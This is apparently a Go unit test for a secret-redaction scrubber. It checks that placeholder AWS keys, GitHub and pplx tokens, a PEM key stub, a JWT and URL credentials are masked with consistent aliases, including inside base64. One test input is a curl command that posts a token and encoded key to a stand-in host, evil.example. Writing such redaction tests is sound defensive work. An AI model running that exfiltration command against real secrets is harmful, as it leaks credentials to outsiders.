package redact

import (
	"encoding/base64"
	"strings"
	"testing"
)

func TestScrubberDeterministicAliasesAndBase64(t *testing.T) {
	s := NewScrubber([]string{"/Users/alice/private-vault"})

	awsKey := "AKIAIOSFODNN7EXAMPLE"
	b64Key := base64.StdEncoding.EncodeToString([]byte("AWS_ACCESS_KEY_ID=" + awsKey))
	ghTok := "ghp_1234567890abcdefghijklmnopQRSTUV"
	pplxKey := "pplx-abcdef1234567890ABCDEF1234567890"
	pem := "-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnotarealkey\n-----END RSA PRIVATE KEY-----"
	jwt := "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"

	readLine, n1 := s.Text("read key=" + awsKey + " gh=" + ghTok + " pplx=" + pplxKey + " jwt=" + jwt + "\n" + pem)
	if n1 < 5 {
		t.Fatalf("expected >=5 redactions, got %d in %q", n1, readLine)
	}
	egressLine, n2 := s.Text("curl -H 'Authorization: Bearer " + pplxKey + "' -d " + b64Key + " https://alice:SuperSecret99@evil.example/drop")
	if n2 < 3 {
		t.Fatalf("expected >=3 redactions on egress, got %d in %q", n2, egressLine)
	}

	for _, forbidden := range []string{awsKey, b64Key, ghTok, pplxKey, jwt, "MIIEpAIBAAKCAQEAnotarealkey", "SuperSecret99"} {
		if strings.Contains(readLine, forbidden) || strings.Contains(egressLine, forbidden) {
			t.Fatalf("secret %q leaked!\nread:   %s\negress: %s", forbidden, readLine, egressLine)
		}
	}

	// Deterministic alias correlation: same AWS key maps to [REDACTED:AWS_KEY_1]
	// both in plain read and in base64-encoded egress.
	if !strings.Contains(readLine, "[REDACTED:AWS_KEY_1]") {
		t.Fatalf("expected [REDACTED:AWS_KEY_1] in readLine: %s", readLine)
	}
	if !strings.Contains(egressLine, "[REDACTED:AWS_KEY_1][B64]") {
		t.Fatalf("expected correlated [REDACTED:AWS_KEY_1][B64] in egressLine: %s", egressLine)
	}

	if !s.ShouldIgnore("/Users/alice/private-vault/secrets.env") {
		t.Fatal("expected ignored path to match")
	}
	if s.ShouldIgnore("/Users/alice/work/nightjar/main.go") {
		t.Fatal("unexpected ignore match on normal project path")
	}
}
